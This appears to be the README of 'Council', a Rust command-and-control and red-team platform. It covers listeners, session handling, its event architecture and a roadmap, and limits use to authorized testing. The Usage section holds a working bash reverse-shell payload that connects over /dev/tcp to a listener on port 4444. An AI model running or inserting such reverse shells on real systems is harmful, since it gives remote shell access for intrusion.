<<<<<<< HEAD
# Council
=======
# Council

**Council** is a modern penetration testing platform built entirely in **pure Rust** with a **native GUI**. Designed for professional red team operations with complete architectural separation between the core engine and graphical interface.

## 🎯 Overview

Council is built from the ground up with:

- **Pure Rust Implementation**: No web technologies, JavaScript, or browser components
- **Native GUI**: Built with `egui` for a responsive, professional interface
- **Event-Driven Architecture**: Every action generates structured, timestamped events
- **Headless Core Engine**: Fully functional without GUI, clean separation of concerns
- **Professional Dashboard**: Modern, dark-mode-first interface for long engagements
- **Session Management**: Structured I/O streams - no terminal corruption
- **Multi-Transport Support**: TCP, HTTP, HTTPS, DNS, and custom transports
- **Tool Deployment System**: Centrally manage enumeration tools
- **Type Safety**: Strong Rust typing prevents entire classes of bugs

## 🏗️ Architecture

```
Council/
├── council-core/        # Core engine library (sessions, listeners, events)
├── council-engine/      # Engine wrapper with IPC communication
├── council-gui/         # Native GUI (egui)
└── council/             # Main binary launcher
```

### Pure Rust Stack

**Backend**:
- Event-driven architecture with publish-subscribe pattern
- Session manager with structured I/O handling
- Listener manager for incoming connections
- File manager for tool deployment
- Payload generator

**Frontend** (Native):
- `egui` immediate-mode GUI
- Dashboard with live statistics
- Session workspace with split-pane layout
- Listener and payload management
- Real-time event feed

## 🚀 Getting Started

### Prerequisites

- **Rust** 1.75+ (`curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh`)

### Building

```bash
# Build all components
cargo build --release

# Run Council
./target/release/council-gui

# Or use the launcher
./target/release/council
```

### Quick Start

```bash
# 1. Build
cargo build --release

# 2. Launch GUI (starts engine automatically)
./target/release/council-gui
```

The GUI will:
- Start the core engine in-process
- Display the dashboard
- Connect all views to the event system

## 📖 Usage

### Creating a Listener

1. Navigate to **Listeners** view
2. Click **Create Listener**
3. Configure:
   - Name: `main-listener`
   - Address: `0.0.0.0`
   - Port: `4444`
4. Click **Create**

The listener will start automatically and begin accepting connections.

### Generating Payloads

1. Navigate to **Payloads** view
2. Select OS type (Linux/Windows)
3. Configure LHOST and LPORT
4. Click **Copy to Clipboard**

**Linux Payload**:
```bash
bash -c 'bash -i >& /dev/tcp/10.10.10.10/4444 0>&1'
```

### Interacting with Sessions

1. Navigate to **Sessions** view
2. Click **Open** on a session
3. Use the session workspace:
   - Type commands in the input field
   - Use Quick Actions for common commands
   - View live output in real-time
   - Background the session to return to list

### Event Stream

All actions generate events visible in:
- **Dashboard**: Live feed of recent activity
- **Logs**: Complete event history

## 🔧 Architecture Details

### Event-Driven Core

Every action generates a structured event:

```rust
pub enum Event {
    SessionEstablished(SessionMetadata),
    CommandExecuted { session_id: SessionId, command: String },
    ListenerStarted { listener_id: ListenerId, address: String },
    // ... and more
}
```

### Session Management

Sessions use structured I/O, not raw PTY:

```rust
pub struct Session {
    stdin_tx: mpsc::UnboundedSender<Bytes>,
    stdout_rx: mpsc::UnboundedReceiver<Bytes>,
    metadata: Arc<RwLock<SessionMetadata>>,
}
```

**Benefits**:
- No terminal corruption
- Clean backgrounding/foregrounding
- Multiple observers of output
- Predictable state transitions

### GUI Architecture

The GUI is built with `egui`, a pure Rust immediate-mode GUI library:

- **Immediate mode**: Simple, predictable rendering
- **Native performance**: No web overhead
- **Cross-platform**: Linux, macOS, Windows
- **Professional styling**: Dark-mode optimized

### Engine-GUI Communication

The engine and GUI communicate through typed Rust channels:

```rust
// Engine emits events
event_bus.publish(Event::SessionEstablished(metadata));

// GUI receives and handles events
while let Some(event) = handle.recv_event().await {
    // Update UI state
}
```

## 🛡️ Security Considerations

- **Authentication**: Currently not implemented - add before production
- **Encryption**: Use in trusted networks only
- **Access Control**: Run with appropriate privileges
- **Logging**: All events are logged locally

## 🏗️ Design Philosophy

Council solves fundamental C2 problems:

| Problem | Traditional C2 | Council Solution |
|---------|---------------|------------------|
| Terminal corruption | Raw PTY | Structured I/O streams |
| Hidden state | Commands disappear | Every action is an event |
| Tight coupling | GUI controls daemon | Clean separation |
| Web overhead | Browser-based | Native Rust GUI |
| Poor UX | Terminal-first | Dashboard-first |

## 📋 Roadmap

### v0.2.0
- [ ] Authentication system
- [ ] Encrypted transports
- [ ] File upload/download
- [ ] HTTP/HTTPS transports
- [ ] Automated workflows

### v1.0.0
- [ ] Multi-user collaboration
- [ ] Database persistence
- [ ] Advanced transports (DNS, SMB)
- [ ] Plugin system
- [ ] Reporting engine

## 🎨 UI Features

- **Dashboard**: Real-time statistics and event feed
- **Listeners**: Visual table with start/stop controls
- **Sessions**: Structured list with detailed metadata
- **Session Workspace**: Split-pane with commands and output
- **Payloads**: OS-specific payload generation
- **Logs**: Complete event history
- **Settings**: Configuration options

## 🧪 Development

### Running Tests

```bash
cargo test
```

### Code Style

```bash
# Format
cargo fmt

# Lint
cargo clippy -- -D warnings
```

## 📄 License

MIT License - See LICENSE file for details

## 🙏 Acknowledgments

- **egui**: Excellent Rust GUI library
- **tokio**: Async runtime
- **Armitage**: Inspiration for GUI-based C2
- **Caido**: Modern security tool UI/UX

---

**⚠️ Legal Notice**: Council is intended for authorized security testing only. Users must comply with all applicable laws and regulations.

**Built with pure Rust.** No web technologies. Native performance. Professional results.
>>>>>>> b6f0243 (Initial commit: Council - Pure Rust penetration testing platform with native GUI)
